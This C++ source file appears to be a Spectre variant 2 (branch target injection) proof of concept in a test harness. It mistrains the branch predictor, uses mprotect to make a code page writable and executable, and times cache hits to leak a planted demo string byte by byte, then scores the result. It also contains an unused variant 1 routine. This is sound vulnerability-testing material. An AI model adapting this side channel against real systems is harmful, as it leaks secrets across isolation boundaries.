#include <stdio.h>
#include <stdlib.h>
#include <emmintrin.h>
#include <x86intrin.h>
#include <cstdint>
#include <string.h>
#include <sys/mman.h>
#include <sched.h>
#include "poc.h"
extern "C" {
  uint64_t memory_access(void *target);
  void branch_predictor(uint64_t relative_target,
                        void *basepos,
                        uint64_t *comparer,
                        void *probe_start);
  uint64_t indirect_call(const void *proc,
                     const void *target_memory,
                     const void *probe_start);
  void touch_and_break(uint8_t *target_memory, uint8_t *probe_start);
}

const char TheAnswer[] = "Answer to the Ultimate Question of Life, The Universe, and Everything is 42";
#define probe_lines  256
uint64_t tat[probe_lines];
uint8_t probe[probe_lines * 4096];
uint8_t fake_probe[probe_lines * 4096];
uint8_t *array=NULL;

int totalcnt, successcnt;

void bounds_check_bypass(const void *target_address) {
  uint64_t comparer = 1;
  uint8_t gateway[] = {0};

  for (int trial = 0; ; ++trial) {
    for (int i = 0; i < probe_lines; i++)
      _mm_clflush(&probe[i * 4096]);

    uint64_t train_and_attack[12] = {};
    train_and_attack[5]
      = train_and_attack[11]
      = reinterpret_cast<uint64_t>(target_address) - reinterpret_cast<uint64_t>(gateway);

    for (auto x : train_and_attack) {
      _mm_clflush(&comparer);
      branch_predictor(x, gateway, &comparer, probe);
    }

    for (int i = 0; i < probe_lines; i++)
      tat[i] = memory_access(&probe[i * 4096]);

    int idx_min = 1;
    for (int i = 1; i < probe_lines; ++i)
      if (tat[i] < tat[idx_min]) idx_min = i;

    if (tat[idx_min] < 100) {
      printf("trial#%d: guess='%c' (score=%lu)\n", trial, idx_min, tat[idx_min]);
      for (int i = 0; i < probe_lines; ++i) {
        if ((i + 1) % 16 == 0)
          printf("% 6lu\n", tat[i]);
        else
          printf("% 6lu", tat[i]);
      }
      break;
    }
  }
}

void do_nothing(uint8_t*, uint8_t*) {}

int branch_target_injection(const void *target_address, int offset, unsigned max_trials) {
  // printf("spectre variant2\n");
  uint8_t train_and_attack[6] = {};
  train_and_attack[5] = 1;

  uint8_t original_prologue = *reinterpret_cast<uint8_t*>(touch_and_break);
  void (*target_proc)(uint8_t*, uint8_t*) = nullptr;
  void *call_destination = reinterpret_cast<void*>(&target_proc);
  uint64_t  calltime;
      unsigned int mix_i=0, junk;
  register uint64_t time1, time2;
  volatile uint8_t * addr;

  for (unsigned trial = 0; trial < max_trials; ++trial) {
    // printf("trial #%d\n",trial);
    for (int i = 0; i < probe_lines; i++){
        _mm_clflush(&probe[i * 4096]);
    }

    for (auto x : train_and_attack) {
      target_proc = x ? do_nothing : touch_and_break;
      array = x ? probe : fake_probe;
      calltime=indirect_call(call_destination, target_address, array);
    }
  for (int i = 0; i < probe_lines; i++){
      mix_i = ((i * 167) + 13) & 255;
      tat[mix_i] = memory_access(&probe[mix_i * 4096]);
    }
    int idx_min = 1;
    for (int i = 1; i < probe_lines; ++i)
      if (tat[i] < tat[idx_min]) idx_min = i;
    //printf("%d\n", calltime);
    if (tat[idx_min] < 100) {
      if (idx_min == (unsigned char)TheAnswer[offset])
        successcnt++;
      return idx_min;
    }
  }
  return -1;
}

int JailbreakMemoryPage(void* target) {
    // printf("mprotect %llx %llx\n", target, (long long)target & ~(4095));
    int res=mprotect( (void*)((long long)target & ~(4095)),4096,PROT_WRITE|PROT_EXEC);
    // printf("mprotect %d\n", res);
  return res;
}

int main(int argc, char **argv) {
    struct poc_options options = poc_parse(argc, argv, 4);
    unsigned n = options.attempts;
    if (n > sizeof(TheAnswer) - 1)
        n = sizeof(TheAnswer) - 1;
    struct poc_result result = poc_results(n, n);
    for(int i=0;i<(int)sizeof(probe);i++)
       probe[i]=i;
    if (JailbreakMemoryPage(reinterpret_cast<void*>(touch_and_break) ) != -1) {
        for (unsigned offset = 0; offset < n; offset++) {
            int guess = branch_target_injection(TheAnswer + offset, (int)offset, options.max_trials);
            result.attempted++;
            if (guess < 0) {
                result.unresolved++;
                result.values[offset] = 0xff;
            } else {
                result.values[offset] = (unsigned char)guess;
                if (guess == (unsigned char)TheAnswer[offset])
                    result.correct++;
            }
        }
    }
    return poc_report("spectrev2", "byte", &result);
}
